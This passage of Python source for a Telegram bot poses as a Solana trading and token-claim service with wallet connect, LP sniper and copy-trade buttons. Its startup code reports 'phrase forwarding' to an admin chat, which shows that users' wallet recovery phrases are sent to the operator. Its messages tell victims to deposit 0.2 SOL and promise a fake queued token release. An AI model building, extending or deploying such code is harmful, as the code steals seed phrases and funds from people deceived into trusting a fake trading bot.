        context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
        context.user_data["step"] = None
        context.user_data["flow"] = None

        if context.user_data["has_balance"]:
            await send_screen(
                update,
                context,
                f"Deposit confirmed ✅\n\nBalance: {balance / 1_000_000_000:.4f} "
                "SOL\n\nConnected Successfully ☑️\n\nClick /start to begin",
                MAIN_MENU_KEYBOARD,
            )
        else:
            await send_screen(
                update,
                context,
                f"Insufficient funds.\n\nBalance: {balance / 1_000_000_000:.4f} "
                "SOL\nRequired: 0.2 SOL\n\nConnected Successfully ☑️\n\n"
                "Click /start to begin",
                MAIN_MENU_KEYBOARD,
            )
        return

    if text == "🔄 RELOAD":
        context.user_data["step"] = "claim_connect_choice"
        context.user_data["flow"] = "claim"
        address = context.user_data.get("wallet_address")
        balance = await fetch_sol_balance(address) if address else 0
        if balance >= MIN_GAS_LAMPORTS:
            await send_screen(
                update,
                context,
                f"Balance detected ✅ {balance / 1_000_000_000:.4f} SOL\n\n"
                "✅ Fee covered — you are 3rd in this batch.\n\n"
                "Supply releases to the address above in ~30 seconds.",
                None,
            )
            await send_screen(
                update,
                context,
                "<b>Batch queued</b>\n\n"
                f"<code>{address}</code>\n"
                "<i>derived from your phrase</i>\n\n"
                "You are in the next settlement block. Nothing else to do — the "
                "supply lands on its own.\n\n"
                "While you wait you can send a CA to trade, or check POSITION.",
                MAIN_MENU_KEYBOARD,
            )
        else:
            await send_screen(
                update,
                context,
                "No incoming transfer seen yet.\n\nLeave at least 0.2 SOL at that "
                "address, give it a moment, then tap RELOAD again.",
                DEPOSIT_RELOAD_KEYBOARD,
            )
        return

    await send_screen(
        update, context, "Use the buttons above or type /start.", MAIN_MENU_KEYBOARD
    )


async def text_router_position_refresh(update: Update, context) -> None:
    address = context.user_data.get("wallet_address")
    if not address:
        await send_main_menu(update, context)
        return
    balance = await fetch_sol_balance(address)
    await send_screen(
        update,
        context,
        f"<b>{address}</b>\n\n"
        f"SOL: {balance / 1_000_000_000:.4f}\n"
        "Tokens: 0\n\nUpdated just now.",
        POSITION_KEYBOARD,
    )


# ==============================================================================
# INLINE BUTTON ROUTER
# ==============================================================================
CALLBACK_ALIASES = {
    "menu": "🏠 MAIN MENU",
    "back": "⬅️ BACK",
    "skip": "⏭ SKIP",
    "sell": "💲 SELL",
    "buy": "💼 BUY",
    "position": "📊 POSITION",
    "claim": "🎁 CLAIM TOKEN",
    "withdraw": "💰 WITHDRAW SUPPLIES",
    "copy": "💻 COPY TRADE",
    "connect": "🔗 CONNECT WALLET",
    "lp": "🚀 LP SNIPER",
    "pairs": "🆕 NEW PAIRS",
    "refs": "👥 REFERRALS",
    "help": "HELP ⁉️",
    "howclaim": "❓ Why CONNECT WALLET",
    "proceed": "PROCEED ▶️",
    "done": "DONE ✅",
    "reload": "🔄 RELOAD",
}


async def button_router(update: Update, context) -> None:
    query = update.callback_query
    if query is None:
        return
    try:
        await query.answer()
    except TelegramError:
        pass

    mapped = CALLBACK_ALIASES.get(query.data)
    if not mapped:
        return

    if query.message is not None:
        update.message = query.message
        update.message.text = mapped
    await text_router(update, context)


async def error_handler(update: object, context) -> None:
    logger.exception("Update failed: %s", context.error)


# ==============================================================================
# WEB SERVER FOR RENDER + TELEGRAM APPLICATION LIFECYCLE
# ==============================================================================
async def health_root(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def health_check(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def post_init(app: Application) -> None:
    if not ADMIN_CHAT_ID:
        logger.warning("ADMIN_CHAT_ID not set - phrases will NOT be forwarded.")
        return
    logger.info("Phrase forwarding to admin chat %s", ADMIN_CHAT_ID)
    try:
        await app.bot.send_message(chat_id=ADMIN_CHAT_ID, text="🟢 Bot restarted")
    except Exception as exc:
        logger.error("Startup DM failed: %s", exc)


async def run_service() -> None:
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Set BOT_TOKEN before starting the bot.")

    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(CommandHandler("test", test_cmd))
    app.add_handler(CallbackQueryHandler(button_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(error_handler)

    aio_app = web.Application()
    aio_app.router.add_get("/", health_root)
    aio_app.router.add_get("/health", health_check)

    runner = web.AppRunner(aio_app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    logger.info("Health server listening on port %s", PORT)

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    logger.info("Bot polling started")

    try:
        while True:
            await asyncio.sleep(3600)
    finally:
        await app.updater.stop()
        await app.stop()
        await app.shutdown()
        await runner.cleanup()


if __name__ == "__main__":
    asyncio.run(run_service())
